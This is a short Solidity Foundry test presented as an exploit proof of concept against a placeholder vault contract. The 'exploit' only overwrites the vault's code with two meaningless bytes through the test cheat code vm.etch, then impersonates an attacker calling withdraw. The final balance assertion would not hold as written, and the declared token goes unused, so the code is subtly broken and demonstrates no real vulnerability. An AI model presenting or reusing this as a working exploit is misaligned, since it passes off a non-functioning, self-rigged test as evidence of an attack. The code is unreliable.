// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;
import "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface IVault { function withdraw(uint256) external; function deposit() external payable; function owner() external view returns (address); }
contract PoC is Test {
    IVault vault = IVault(0x1111111111111111111111111111111111111111);
    address attacker = address(0xBEEF);
    IERC20 token = IERC20(0x3333333333333333333333333333333333333333);
    function _swap() internal { vm.etch(address(vault), hex'6001'); }
    function test_exploit() public {
        _swap();
        vm.prank(attacker);
        vault.withdraw(1 ether);
        assertGt(attacker.balance, 0);
    }
}
